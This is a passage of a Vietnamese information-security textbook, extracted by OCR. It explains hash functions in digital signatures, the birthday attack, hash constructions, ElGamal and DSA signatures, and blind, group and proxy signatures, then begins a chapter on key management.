+ Tính chất 1 cần cho việc sinh chữ ký một cách hiệu quả (chữ ký lên (hX rõ ràng sẽ ngắn hơn rất nhiều lên trực tiếp X).
+ Tính chất 2 và 3 được dùng để chống lại những kẻ giả mạo chữ ký.
Nếu như một kẻ giả mạo Mallory có thể tạo ra được một cặp thông báo X≠X‟với sao cho đối với Alice thì X là có lợi còn X‟ là bất lợi, thì Mallory có thể dễ dàng xin được chữ ký của Alice lên X và sau đó Mallory sẽ đánh tráo hai văn bản X và X‟, tức là sử dụng văn bản để làm hại Alice
2. Có thể chứng minh được rằng tính phi đụng độ dẫn đến tính một chiều (one- way), vì vậy chỉ cần xây dựng các hàm băm với tính phí đụng độ cao là đủ.
3. Một hệ DS mạnh với hàm băm tốt có thể lại kết hợp nên một hệ chữ ký yếu, do đó cần phải thận trọng trong việc kết hợp đó.
Hình 4.1: Hệ sinh chữ ký điện tử có sử dụng hàm băm
)
(
)
( X
H
X
H ′
=
)
(
)
( X
H
X
H ′
=
))
'
(
)
(
,
'
( X
S
X
S
X
A
A
=
H D
A
X
C X•D
A
(H(X))
Concatenation
H(X)
Bé t¹o ch÷ ký
E
A
+
Bé kiÓm ®Þnh ch÷ ký
H
0 - Accept
1 - Reject
D
A
(H(X))
X•D
A
(H(X))
(H(X)


![is-textbook trang 97](../assets/is-textbook/p0097.webp)


## Trang 98
<a id="p98"></a>

Cơ sở An toàn Thông tin – 2014
97 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
4.2.1 Đụng độ
Rõ ràng là với không gian giá trị băm nhỏ hơn không gian tin về mặt kích thước thì chắc chắn sẽ tồn tại đụng độ (collision), nghĩa là có hai bản rõ X≠X’ mà giá trị băm của chúng giống nhau nghĩa là hX
=hX’
. Điều này có thể thấy rõ ràng qua nguyên lý
Diricle - Nếu có n+1 con thỏ được thả vào n cái chuồng thì phải tồn tại ít nhất một cái chuồng mà trong đó có ít ra là hai con thỏ ở chung.
Ví dụ 4.2 Giả sử không gian tin là Zp
* = {1,2,...,p-1} và không gian giá trị băm là Zq
*={1,2,...,q-1} với q là nguyên tố và p>q.
Chọn một số g∈ Zq
*.
Để “băm” một tin X chúng ta sử dụng hàm băm: h(x) = gx (mod q).
Ví dụ chọn p=15, q=11, g=3 ta có:
Nếu ta sử dụng chuỗi 4 bit để biểu diễn các tin thì H(0010) = H(0111)
Trong thực tế người ta thường chọn không gian băm cỡ khoảng 64bit, 128 bit ...
Trong khi đó các văn bản thực tế lớn hơn nhiều, cỡ Kb trở lên, cho nên việc tồn tại đụng độ là chắc chắn. Tuy nhiên nếu sử dụng hàm băm mật mã có không gian băm lớn được chế tạo tốt (an toàn) thì việc tìm ra đụng độ đòi hỏi khối lượng tính toán lớn đến mức phi thực tế (infesible computation).
Việc chế tạo các hàm băm phi đụng độ là rất khó. Nhiều hàm băm được phát minh bởi các nhóm có tên tuổi trên thế giới sau một thời gian xuất hiện đã bị những người khác chỉ ra những đụng độ tồn tại và không được công nhận là an toàn nữa.
4.2.2 Birthday attack
Như ta đã biết, có một dạng tấn công gỉa mạo nguy hiểm đối với các hệ chữ ký điện tử có dùng hàm băm là kẻ tấn công tìm cách tạo ra được những văn bản X và X’ có nội dung khác nhau (một có lợi một có hại cho bên A, người sẽ bị lừa để ký vào) mà có giá trị băm giống nhau. Kẻ thù có thể tìm cách tạo ra một số lượng rất lớn các văn bản có nội dung không thay đổi nhưng khác nhau về biểu diễn nhị phân (đơn giản là việc thêm bớt các dấu trắng, dùng nhiều từ đồng nghĩa thay thế nhau ...) sau đó sử dụng một
32 = 9 (mod 11)
33 = 5 (mod 11)
34 = 4 (mod 11)
35 = 1 (mod 11)
36 = 3 (mod 11)
37 = 9 (mod 11)
Collision!


## Trang 99
<a id="p99"></a>

Cơ sở An toàn Thông tin – 2014
98 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội chương trình máy tính để tính giá trị băm của các văn bản đó và đem so sánh với nhau để hi vọng tìm ra một cặp văn bản có đụng độ.
Như đã nêu ở phần trên thì để chắc chắn có thể tìm được một đụng độ như vậy số văn bản cần được tính giá trị băm phải lớn hơn kích thước không gian băm. Chẳng hạn như nếu hàm băm có không gian băm 64 bit thì số lượng văn bản cần được đem ra nạp vào chương trình thử này phải là ít nhất 264, một con số quá lớn đến mức hàng thế kỷ nữa cũng không thực hiện xong!
Tuy nhiên nếu như kẻ tấn công đem thử với một lượng văn bản ít hơn nhiều, trong phạm vi có thể tính toán được, thì xác xuất để tìm được đụng độ có đáng kể hay không? Và câu trả lời thực đáng ngạc nhiên, xác xuất này có thể vẫn khá lớn, tức là có nhiều hy vọng tìm được đụng độ dù tập văn bản đem thử không lớn lắm. Bản chất của hiện tượng này có thể được minh hoạ rõ qua một phát biểu, thường gọi là Nghịch lý
Ngày sinh nhật (Birthday Paradox) như sau: Trong một nhóm có 23 người bất kỳ, xác xuất để có hai người có cùng một ngày sinh nhật là không ít ½.
Một cách tổng quát, giả sử một hàm băm có m giá trị băm khác nhau (tức là kích thước của không gian output của hàm băm là m). Nếu chúng ta có k giá trị băm từ k thông tin được chọn ngẫu nhiên khác nhau, thì xác xuất để có ít nhất một đụng độ là:
(*)
Với e là hằng số Ơ - le: e ≈ 2.7
Ước lượng xác xuất này phụ thuộc vào kích thước của không gian băm (m) và số lượng văn bản thông tin được thử đến chứ không phụ thuộc vào hàm băm đều sử dụng.
Tức là kích thước của không gian băm xác lập một chặn dưới (lower bound) cho xác xuất trên.
Ví dụ 4.3: Trong nghịch lý ngày sinh nhật nói trên, thì ta có thể thấy k = 23, m =
365, do đó xác xuất tồn tại 2 người có cùng ngày sinh nhật là:
Công thức nói trên cho phép xác định số lượng thông tin (k) cần thiết để có thể tìm được một đụng độ giá trị băm với xác suất đủ lớn, khi hàm băm xác định trước.
Ngược lại nó cũng cho phép tính được kích thước tối thiểu của đầu ra hàm băm để có thể chống lại được hiệu ứng Birthday attack một cách có hiệuquả.
m
k
k
e
k
m
P 2
)
1
(
1
)
,
(
−
−
−
>
5
.
0
7
.
2
1
1
)
23
,
365
( 7
.
0
365
.
2
22
.
23
>
−
≅
−
>
−
e
P


## Trang 100
<a id="p100"></a>

Cơ sở An toàn Thông tin – 2014
99 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Ví dụ 4.4: Giả sử kẻ thù có khả năng tính toán trên tập giá trị băm đến 1020. Cần xác định không gian băm để xác xuất kẻ thù có thể tìm ra được một đụng độ là nhỏ hơn 10-3.
Áp dụng ước lượng xác suất trên ta thấy P(m,k) > ≈0.001 → e-k(k-
1)2m = 0.999. Từ đó ta có thể ước lượng m hợp lý:
Như vậy không gian băm cần đảm bảo lớn hơn 2×1039, tức là kích thước giá trị băm sẽ không nhỏ hơn log2
2×1039=131 bit
Tìm đụng độ trên không gian văn bản có kích cỡ 232 là một điều hiện thực đối với ngay cả các máy tính PC bình thường. Việc nghiên cứu Birthday Paradox cho ta thấy lượng văn bản cần đưa ra thử có thể là rất nhỏ so với không gian băm (232 so với
264) mà xác suất tìm được đụng độ là khá cao (≥50%). Điều này cho thấy một mối hiểm hoạ cho các hệ dùng hàm băm có không gian output nhỏ. Phép tấn công này được gọi là Tấn công ngày sinh nhật (Birthday attack).
m
k
k
e 2
)
1
(
1
−
−
−
39
2
2
2
2
10
2
6
.
4
3
.
3
4
.
1
2
999
.
0
log
log
2
)
1
(
×
≥
≅
−
=
−
=
−
−
k
m
m
k
e
m
k
k


## Trang 101
<a id="p101"></a>

Cơ sở An toàn Thông tin – 2014
100 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
4.3 CÁC KỸ THUẬT LÀM HÀM BĂM
Các kỹ thuật để chế tạo được hàm băm có thể chia ra làm ba loại:
- Dựa trên việc áp dụng các hệ mã khối theo mật mã khoá bí mật đối xứng (SKC)
- Dựa trên các phép toán số học đồng dư
- Các hàm thiết kế băm đặc biệt
4.3.1 Các hàm băm chế từ hệ SKC
Việc tạo ra các hàm băm nhờ áp dụng kỹ thuật SKC là một ý tưởng hết sức tự nhiên, tuy nhiên không phải là dễ dàng thực hiện. Có nhiều sơ đồ đã được đề xuất nhưng sau đó lần lượt bị bác bỏ.
Sơ đồ sử dụng chế độ CBC (mã khối móc xích)
Phương pháp này đã được sử dụng làm chuẩn cho việc chứng thực trong ngân hàng (banking authentication), cụ thể là các chuẩn ANSI 9.9, ANSI 9.19, ISO 873-1.
Hình vẽ 4.2: Hàm băm sử dụng SKC với chế độ CBC
Ta thấy, để bên nhận có thể tính được H(X) thì nó cũng phải có khoá Z, đấy chính nhược điểm của phương pháp này. Nếu như khoá Z này chẳng may rơi vào tay kẻ thù thì nó sẽ dễ dàng có thể tấn công hệ thống sử dụng hàm băm này.
Sơ đồ Rabin-Matyas-Davies-Price (RMDP)
X = X1
X2
...
H0
= 0 (hay một số ngẫu nhiên nào đó)
Ở đây, tất nhiên các TIN phải được chặt thành các khối có kích cỡ bằng khoá của hệ mã E. Giá trị băm là H(X) = (H0
,Ht
).
Người ta chứng minh được rằng với không gian băm chỉ là 64bit thì H(X) không phải là one-way, tức là cho Y=H(X), việc tìm ngược được X là khả thi.
Sơ đồ Davies-Meyer (DM hash)
X = X1
X2
...
)
(
1
−
=
i
X
i
H
E
H
i
E
+
X
i
Y
i
Z
X = X
1
X
2
X
3
... X
n
Y
i
= E
z
(X
i
⊕ Y
i-1
)
H(X) = Y
n


![is-textbook trang 101](../assets/is-textbook/p0101.webp)


## Trang 102
<a id="p102"></a>

Cơ sở An toàn Thông tin – 2014
101 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
H0
= vector khởi tạo là một số ngẫu nhiên nào đó
Kết luận
- Việc xây dựng các hàm băm từ các mã khối đòi hỏi phải có phân tích tính an toàn một cách cẩn thận
- DM được coi như là an toàn nếu sử dụng với các mã khối kích thước 128 bit
- Không có hệ nào khác đã được đề xuất mà được chứng minh là an toàn.
4.3.2 Các hàm băm dựa trên các phép toán số học đồng dư
QCMDC (Quadratic Congruential Manipulation Detection Code)
Được đề xuất bởi Jueneman (1983).
Bản rõ được chia thành các khối m bit. H0 là giá trị khởi đầu được chọn ngẫu nhiên và giữ bí mật ( vì thế vẫn được gọi là hàm băm có khóa - keyed hash function).
Các bước xây dựng hàm băm như sau:
M là một số nguyên tố sao cho M ≥ 2m-1,
Hi
= (Hi-1
+ Xi
)2 (mod M)
Hn
sẽ là giá trị băm
Hệ này đã bị phá (Coppersmith).
Davies-Price (1985)
Chia văn bản thành các khối có m-d bit:
X = X1
X2
X3
... Xn
Hi
= (Hi-1
⊕ Xi
)2 (mod M), H0
=0
M là luỹ thừa của 2.
Hệ này bị chứng minh là không đảm bảo tính một chiều (Girault)
4.3.3 Các hàm băm được chế tạo đặc biệt
Ngoài các kỹ thuật thông thườn nói trên người ta đã tìm nhiều cách rất riêng biệt khác nhau để chế tạo ra những hàm băm có độ tin cậy cao. Thông thường những sơ đồ này rất phức tạp và có những cấu trúc đặc biệt, nên không trình bày đầy đủ ở đây. Sau đây là một số các hàm băm nổi tiếng.
MD5 (Rivest 1992)
1
1
)
(
−
−
⊕
=
i
i
X
i
H
H
E
H
i


## Trang 103
<a id="p103"></a>

Cơ sở An toàn Thông tin – 2014
102 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Đây là một trong các hàm băm có tiếng nhất và được sử dụng thông dụng:
+ Nó lấy vào các khối đầu vào 512 bit và sinh ra các giá trị băm 128 bit.
+ Được tin là phi đụng độ và one-way
+ Thuật toán MD5 được thiết kế cho phép chạy tốt nhất trên các máy tính 32 bit.
Nó sử dụng các phép toán đơn giản như phép cộng modulo 32, do đó thích hợp với ciệc mã hoá cho các bộ xử lý 32 bit.
SHA (Secure Hash Function)
Đây là một thuật toán được đề xuất và bảo trợ bởi cơ quan NIST để sử dụng đối với hệ chữ ký DSA (cũng là một dự chuẩn cho chữ ký điện tử). Nó cho giá trị băm là
160 bit và được thiết kế với cùng một tiếp cận như MD5.
HAVAL
Một hệ băm của Australia cho phép thay đổi kích thước giá trị băm. Cấu trúc rất giống như MD5.
Snefru Mekle (1989)
+ Là hàm băm có khóa (keyed hash function)
+ Cho phép 1 trong 2 lựa chọn kích thước giá trị băm là 128 bit và 256 bit
+ Eli Biham đã chỉ ra một đụng độ cho trường hợp 128 bit
★
4.5 CÁC HỆ CHỮ KÝ KHÁC RSA
4.5.1 El-Gamal
Được xây dựng trên tính khó của việc tính toán logarit trên không gian Zp khi mà p là số nguyên tố.
Thuật toán
+ Alice chọn một số nguyên tố lớn p sao cho p-1 có một ước số nguyên tố lớn
+ Giả sử a là phần tử cấu trúc (primitive element) của Zp
: {ai, i=0,p-1} ≡ Zp
*.
+ Alice chọn x và tính y=ax (mod p).
+ Khoá công khai là p,a,y. Khoá bí mật là x.
Để ký một bản rõ X:
+ Alice chọn một số nguyên k, 1 ≤ k ≤ p-1 sao cho gcd(k,p-1) =1
+ Cô ta tính r=ak (mod p).
+ Tính s=k-1(X-xr) (mod p-1)
+ Tính s=k-1(X-xr) (mod p-1)


## Trang 104
<a id="p104"></a>

Cơ sở An toàn Thông tin – 2014
103 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
+ TIN với chữ ký là: (X||(r,s))
Để kiểm định chữ ký, làm như sau:
Ví dụ 4.5
Chọn p=11, a=2
Khoá bí mật x=3
Khoá công khai: 23=8 (mod 11)
Để ký lêm văn bản X=9:
+ chọn k=7
+ tính k-1=3 (mod 10)
+ r=ak=27=7 (mod 11)
+ s= 3(9-7.3) ±10 = 4
+ Văn bản đã ký là (X,r,s) = (9|| (7,4))
Kiểm định chữ ký:
29 = 6 = 87 × 74 (mod 11)
DSA
Được đề xướng bởi NIST, công bố năm 1994
Những phê bình chống lại DSA:
+ không dùng được cho mã hoá dữ liệu và phân phối khoá
+ được phát triển bởi NSA (cơ quan an ninh Hoa kỳ) và do đó không đáng tin
+ Kích thước khoá quá nhỏ
★
4.6 CÁC HỆ DS ĐẶC BIỆT
Bên cạnh các hệ chữ ký thông thường với công dụng tương tự như chữ ký tay truyền thống, người ta đã sáng tạo nhiều các thể loại chữ ký đặc biệt để phục vụ cho các tình huống đặc biệt của thực tế giao dịch trong đời sống. Các hệ này đều đòi hỏi những sáng tạo riêng về thuật toán và nhiều khi khá phức tạp. Sau đây ta nêu qua một số ví dụ.
4.6.1 Chữ ký mù (Blind signature)
Trong hệ chữ ký thông thường, người ký phải được nắm rõ nội dung văn bản cần kỹ, có thể lưu bản sao. Với chữ ký số, vấn đề an toàn cơ bản nhắc lại ở đây, khi B s r
X r
y
a ×
=


## Trang 105
<a id="p105"></a>

Cơ sở An toàn Thông tin – 2014
104 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội ký vào văn bản M mà A tạo ra, việc A có thể thay đổi bóp méo văn bản M sau đó phải được phòng chống. Nói cách khác, khi A xin được từ B văn bản có chữ ký
M||S=SB
(M), A sẽ không thể tạo ra được một cặp M’||S’, mà S’=SB
(M’). Như vậy, hệ
chữ ký đảm bảo cho B luôn luôn làm chủ việc mình ký lên cái gì.
Trong hệ chữ ký mù (blind signature), ngược lại, người ký sẽ không được làm chủ thực sự lên nội dung mà mình ký. Nói cách khác, khi B ký lên M do A tạo ra, sau đó A có thể tạo ra M’||S’=SB
(M’), mà B thì không thể biết được M’ dù đã lưu M trước đó. Chính vì vậy hệ chữ ký này được gọi là Blind Signature (người ký như bị bịt mắt).
Tuy nhiên hệ chữ ký cũng đảm bảo cho người ký B khả năng kiểm tra tính hợp lệ của thông tin cần ký. Nói cách khác cách thức tạo ra M và M’ của A vẫn được kiểm soát và
A không thể tạo ra một văn bản có nội dung bất kỳ với chữ ký của B để làm hại B được. Có thể so sánh một cách hình ảnh, khái niệm và việc tạo ra chữ mù với một quá trình thực hiện trong thế giới thực như sau. A chuẩn bị một văn bản M, cho vào một phòng bì A4, có kèm một tờ giấy than, rồi dán lại và đưa cho B. B chỉ có thể ký lên phía ngoài phong bì, nhưng chữ ký sẽ được tạo ra trong văn bản bên trong thong qua tờ giấy than. Mặc dù B không thể biết được nội dung thật của văn bản này, nhưng có thể đánh giá được tính trung thực của A (không tạo ra gì xấu cho B) mà một phép kiểm tra theo phương pháp thách thức-đáp ứng.
Sự “ngược đời” và ý nghĩa của khái niệm chữ ký mù sẽ được giải thích bằng ứng dụng của nó được trình bày dưới đây. Đó là việc xây dựng hệ thanh toán tiền mặt điện tử, trong đó khái niệm tiền mặt được xây dựng thông qua việc đảm bảo tính vô danh của đồng tiền – người kiểm ngân thu về tiền mặt không thể biết nguồn gốc, tức là mỗi đồng tiền đã đến từ đâu. Hệ tiền mặt điện tử này đáp ứng được cái gọi là quyền sở hữu thông tin riêng tư của người sử dụng (user privacy) trong thế giới thương mại điện tử mà hiện nay điều này vẫn chưa được quan tâm thoả mãn3.
Ở đây ta có thể hình dung các hệ e-cash (tiền mặt điện tử) như là mô phỏng của việc tiêu tiền mặt trong cuộc sống nhưng được thực hiện trong môi trường mới - thanh toán điện tử. Đồng tiền chẳng qua chỉ là một chuỗi bit, được nhà băng phát hành. Khi cần người sử dụng sẽ đến nhà băng để rút tiền điện tử này, trừ vào tài khoản của anh ta trong ngân hàng. Lúc đến cửa hàng mua bất kỳ thứ gì, người sử dụng cũng có thể thanh
3 Hiện nay trong các phương pháp thanh toán đang thịnh hành trên Internet, phương pháp lập hồ sơ thanh toán (billing) hay sử dụng thẻ tín dụng (credit card), các công ty bán hàng hay credit card hoàn toàn có thể theo dõi được bạn thích mua loại hàng gì, đó là một dạng thông tin có ích cho họ, có thể bán lại cho các đối tượng quan tâm. Đây rõ ràng là điều mà khách hàng không mong muốn. Hệ tiền mặt điện tử nếu xây dựng thành công sẽ giúp đảm bảo tuyệt đối tính riêng tư (privacy) cho khách hàng khi tham gia thương mại điển tự, tương tự như mua bán bằng tiền mặt ngoài đời thường.


## Trang 106
<a id="p106"></a>

Cơ sở An toàn Thông tin – 2014
105 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội toán bằng đồng tiền điện tử này. Cửa hàng chỉ chấp nhận đồng tiền con số này khi họ kiểm định thấy đúng là do nhà băng tạo ra (có chữ ký của nhà băng). Cửa hàng sau đó sẽ gửi số tiền điện tử này về nhà băng để chuyển vào tài khoản của họ. Tuy nhiên nếu tiền điện tử do chính nhà băng tạo ra và phát hành cho từng người sử dụng thì nhà băng có thể tạo ra cơ sở dữ liệu để lưu trữ các thông tin cụ thể là phát đồng tiền số nào cho người sử dụng nào. Những thông tin này nếu có thể đem kết hợp với „sổ sách‟ của các cửa hàng thì hoàn toàn có thể truy ra được người sử dụng đã dùng đồng tiền đó để mua gì, nghĩa là đồng tiền không phải là vô danh như là tiền mặt thông thường (tất nhiên
làm được điều này phải có sự “thông đồng” của hai bên là nhà băng và bên bán hàng;
điều này có thể xảy ra khi bên bán hàng là các siêu thị lớn, muốn tìm cách nắm được thói quen mua bán của từng người mua). Chính vì thế đồng tiền này phải được tạo ra trên cơ sở phối hợp của người rút tiền (withdrawer) và nhà băng sao cho cuối cùng nhà băng có ký lên mà không thể biết được đồng tiền - con số đó cụ thể là gì. Rõ ràng đây chính là ứng dụng điển hình của chữ ký mù (blind signature).
Ví dụ 4.6: một ví dụ đơn giản thể hiện một cách xây dựng và ứng dụng của blind signature trong hệ tiền mặt điện tử (e-cash):
Hệ chữ ký dựa trên tính khó của phép lấy căn bậc ba theo modul đồng dư N khi không biết PTTSNT của N. Alice khi muốn đưa nhà băng ký lên một văn bản x nào đó, sẽ sử dụng một nhân tử (bí mật) ρ: đáng nhẽ đưa thẳng cho nhà băng giá trị băm h(x) thì đưa giá trị như sau thay vì:
(mod N)
Nhà băng ký lên, tức là tính căn bậc 3 của trị đó (chỉ nhà băng làm được vì mình nó nắm được PTTSNT của N), rồi gửi trả cho Alice
(mod N)
Alice chỉ việc chia giá trị nhận được này cho ρ thì thu được h(x)1/3 tức là chữ ký của nhà băng, trong khi nhà băng chỉ biết mỗi trị tức là không thể biết được h(x). Alice có (x, h(x)1/3) như một đồng tiền mặt (giá trị phải được qui định trước), khi đi mua hàng (trên Web chẳng hạn) có thể trả cho Bob-người bán hàng hay cung cấp dịch vụ. Bob sẽ kiểm tra một đồng tiền (a,b) bằng phép kiểm tra:
1. Tính s=b3
2. Tính t=h(a)
3. So sánh s và t, nếu bằng nhau thì chấp nhận
Sau này đồng tiền điện tử đó sẽ được Bob gửi về cho nhà băng để được thanh toán vào tài khoản của anh ta (deposit).
3
)
( ρ
×
x
h
h x
( ) /
1 3 × ρ
h x
( ) /
1 3 × ρ


## Trang 107
<a id="p107"></a>

Cơ sở An toàn Thông tin – 2014
106 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
4.6.2 Group signature
Tình huống thực tế minh hoạ cho loại chữ ký này như sau: Một công ty có nhiều máy tính được nối với nhau trong một mạng cục bộ, các máy này được đặt trong một số phòng ban bộ phận. Mỗi phòng chỉ có một máy in mà chỉ các cán bộ của phòng mới được in ra thôi. Vì vậy người ta muốn một cơ chế để việc in này có thể thực hiện mà kiểm soát được không cho người ngoài phòng có thể in được, trong khi mỗi yêu cầu in lại không cần phải nêu rõ tên người yêu cầu để tránh xâm phạm tính riêng tư của công việc.
Như vậy một hệ chữ ký sẽ được thiết lập sao cho chỉ có những người nằm trong một nhóm nào đó - trong cùng phòng - là có thể tạo ra được chữ ký mà người kiểm định - trong ví dụ trên là máy in hay chương trình quản máy in - kiểm tra và chấp nhận.
Chữ ký này chỉ nói lên người ký nằm trong nhóm đó thôi chứ không nói lên đích xác đó là người nào nên giữ được tính bí mật riêng tư của người ký. Tuy nhiên hệ chữ ký đặc biệt này còn có một tính chất đặc biệt nữa là: nếu như cần thiết, một người thẩm quyển có thể “mở” được một chữ ký ra để xem ai cụ thể trong nhóm đã ký. Ứng dụng của nó là nếu như chương trình quản máy in cho thấy có người đã quá lạm dụng thì trưởng phòng có thể sử dụng quyền hạn của mình để “phanh phui” những chữ ký lên các yêu cầu in tốn kém đó, sau đó có biện pháp phạt người lạm dụng như nộp tiền phạt.
Khả năng này làm cho tất cả mọi người phải biết điều đối với máy in của công nếu không muốn bị “bêu tên”.
Hệ chữ ký trên do đó được gọi là hệ chữ ký nhóm (group signature)
4.6.3 Undeniable signature
Đây là chữ ký mà thuật toán kiểm định đòi hỏi phải có sự tham gia của người ký. Thực chất đây là chữ ký có tính chất không thể chuyển giao được (untransferable):
Chỉ có ý nghĩa đối với người nhận là người có trao đổi làm ăn với người ký, khi chuyển nó cho một người khác thì không có tác dụng nữa (không thể kiểm định được chữ ký nữa). Các văn bản có chữ ký này không nhằm vào mục đích đem đi công bố ở nơi khác mà chỉ có tính chất giấy phép. Vì thế nếu sao chép là mất ý nghĩa.
Chữ ký này được dùng trong việc bán các sản phẩm phần mềm: các hãng phần mềm sẽ bán các sản phẩm của mình có chữ ký chứng tỏ tính bản quyền. Việc kiểm định đòi hỏi phải liên lạc với hãng này. Nếu như có việc một con buôn nào đó bán phần mềm sao chép thì lúc người mua đòi kiểm định sẽ bị lộ ngay vì không thực hiện được.
4.6.4 Multisignature (Đồng ký)
Ơ đây, chữ ký không phải là của một người mà của một nhóm người. Muốn tạo được chữ ký, tất cả những người này cùng phải tham gia vào protocol. Tuy nhiên chữ


## Trang 108
<a id="p108"></a>

Cơ sở An toàn Thông tin – 2014
107 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội ký có thể được kiểm định bởi bất kỳ ai. Đây là trường hợp dành cho thực tế của việc đưa ra những quyết định do nhiều người.
4.6.5 Proxy signature (chữ ký uỷ nhiệm)
Hệ chữ ký này dành cho các trường hợp mà người chủ chữ ký bị ốm không có khả năng làm việc hay là đi vắng đến một nơi không có phương tiện mạng máy tính cần thiết để ký. Vì vậy chữ ký uỷ nhiệm được tạo ra để người chủ có thể uỷ nhiệm cho một người nào đó ký thay. Tất nhiên chữ ký uỷ nhiệm phải có các thuộc tính riêng thêm vào:
+ Chữ ký uỷ nhiệm là phân biệt với chữ ký thường, và người được uỷ nhiệm không thể tạo được chữ ký chủ (chữ ký thường của người chủ).
+ Chữ ký uỷ nhiệm cũng có chức năng chứng thực như chữ ký chủ, chỉ có người chủ và người được uỷ nhiệm mới có thể tạo ra được chữ ký này. Người nhận được văn bản có thể hoàn toàn tin tưởng vào chữ ký đó như chữ ký chủ.
+ Người chủ có thể xác định được danh tính người ký từ một chữ ký uỷ nhiệm
+ Người được uỷ nhiệm ký không thể chối cãi được nếu đã ký một văn bản uỷ nhiệm hợp lệ (Tức là anh ta không thể chối đổ cho ai khác hay chính người chủ đã ký mà lại nói là anh ta ký).


## Trang 109
<a id="p109"></a>

Cơ sở An toàn Thông tin – 2014
108 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP MỞ RỘNG
1. Phân tích sự khác biệt giữa chữ ký truyền thống và chữ ký điện tử.
2. Tác sao nói chữ ký điện tử có hai công dụng: vừa xác thực văn bản vừa xác thực danh tính người ký.
3. Một thủ tục gửi có biên nhận đã được đơn giản hóa với bước 1 đơn giản như sau: A→ B: Y= EZB
(DzA
(X)). Phân tích rõ xem trường hợp nào thủ tục đơn giản hóa này có thể sử dụng được.
4. Với sơ đồ chữ ký đơn giản ban đầu, phân tích chi tiết khả năng tấn công của kẻ địch theo kiểu lắp ghép khối
5. Phác thảo một sơ đồ chữ ký chi tiết sử dụng thuật toán RSA và xây dựng ví dụ minh họa bằng số.
6. Với trường hợp không gian băm là 64 bit, khi đem thử một lượng văn bản là
232 thì xác xuất để tìm thấy đụng độ là bao nhiêu?
7. Hãy nêu một phương pháp để tạo ra 232 văn bản có nội dung cơ bản là như nhau, nhưng giá trị băm của chúng hầu hết khác nhau.
8. Hãy nêu một phương pháp để xây dựng 2 văn bản có nội dung đối nghịch nhau nhưng lại có giá trị băm trùng nhau.
9. Nhược điểm của hàm băm chế tạo từ sơ đồ sử dụng thuật toán mật mã khối là gì?
10. Tìm cách chứng minh nghịch lý Birthday dạng tổng quát, tức là hệ thức (*).
Gợi ý: Giả sử xác xuất để một văn bản bất kỳ khi đem băm thu được một giá trị xác định trước, là p (p=1/m) thì hãy chứng minh xác xuất để k văn bản bất kỳ có các giá trị băm không trùng nhau là:
P(k văn bản không trùng nhau) = )
)
1
(
1
)...(
3
1
)(
2
1
)(
1
( p
k
p
p
p −
−
−
−
−


## Trang 110
<a id="p110"></a>

Cơ sở An toàn Thông tin – 2014
109 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Chương V
QUẢN LÝ KHÓA
Trong chương này chúng ta sẽ làm quen với các vấn đề xung quanh khóa mật mã, như lập khóa, trao chuyển khóa, quản lý khóa, lưu trữ và phục hồi khóa. Khóa là một dạng thông tin đặc thù, then chốt trong mọi hoạt động bảo mật. Vì vậy, cần có những cơ chế, thuật toán đặc biệt để tạo lập và thác tác đối với khóa.
Chương này sẽ trình bày những vấn đề cơ bản nhất về quản lý khóa đối với mật mã khóa đối xứng (SKC) cũng như mật mã khóa công khai (PKC). Những vấn đề quản lý khóa có những nét khá đặc thù, tách biệt đối trong mỗi hệ nguyên lý mật mã này.
Trong SKC, nét đặc thù là vấn đề làm sao xác lập được khóa bí mật chung thông qua một kênh liên lạc công cộng giữa hai cá nhân chưa có gì chung trước đó. Với PKC, tưởng chừng sử dụng khóa công khai vấn đề sẽ đơn giản hơn, nhưng lại nảy sinh sự phức tạp trong quản lý chính khóa công khai đó, nhằm đảm bảo tính an toàn (chống tấn công sửa đổi, thay thế khóa). Vì vậy mặc dù các giao thức thiết lập quan hệ ban đầu với PKC là đơn giản hơn, nhưng ta phải xây dựng khái niệm chứng chỉ khóa công khai và một hạ tầng quản lý chúng để giải quyết các vấn đề về an ninh.
Các nội dung cơ bản của chương:
- Xác lập và trao chuyển khóa trong SKC
- Xác lập khóa SKC thông qua sử dụng PKC
- Quản lý khóa công khai và hạ tầng chứng chỉ khóa
- Hạ tầng khóa mật mã công khai (Public Key Infrastructure)
- Đọc thêm: Giao thức thống nhất khoá Diffie-Hellman
Cũng trong chương nay, lần đầu tiên chúng ta sẽ làm quen với giao thức mật mã, cụ thể là các giao thức chuyên về xác lập và trao chuyển khóa (Sau này sẽ có một chương đầy đủ giới thiệu về giao thức mật mã). Một cách tóm tắt, giao thức mật mã này là một giao thức, tức là chuỗi các bước thủ tục để thực hiện một giao dịch thông tin số giữa ít nhất 2 bên tham gia, mà trong đó các yêu cầu về an toàn và bảo mật được xác lập từ ban đầu như mục tiêu phải đạt được, nhằm mục đích chống lại những ý đồ gian/sai của các bên tham gia cũng như kẻ tấn công bên ngoài. Các giao thức này thường sử dụng một dạng cú pháp điển hình thường thấy trong các bước thủ tục truyền tin giữa các bên tham gia, chẳng hạn như hai ví dụ đơn giản dưới đây:
- X → Y : { Z || W } kX,Y
: Bên X gửi bên Y một bản tin mật, nội dung gồm 2 phần X và W kết nối, sau đó được mã hóa bằng khóa đối xứng chia sẻ giữa X và Y.


## Trang 111
<a id="p111"></a>

Cơ sở An toàn Thông tin – 2014
110 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- A → T : { Z } kA
|| { W } kA,T
: Bên A gửi bên T một văn bản là kết nối của hai bản mã độc lập, một bản mã có nội dung Z được mã hóa bởi khóa riêng của A (có thể bí mật hoặc công khai, tùy theo hoàn cảnh), và bản mã có nội dung W được mã hóa bởi kA,T
, khóa đối xứng chia sẻ giữa A và T
5.1 XÁC LẬP VÀ TRAO CHUYỂN KHÓA BÍ MẬT TRONG SKC
5.1.1 Khóa phiên
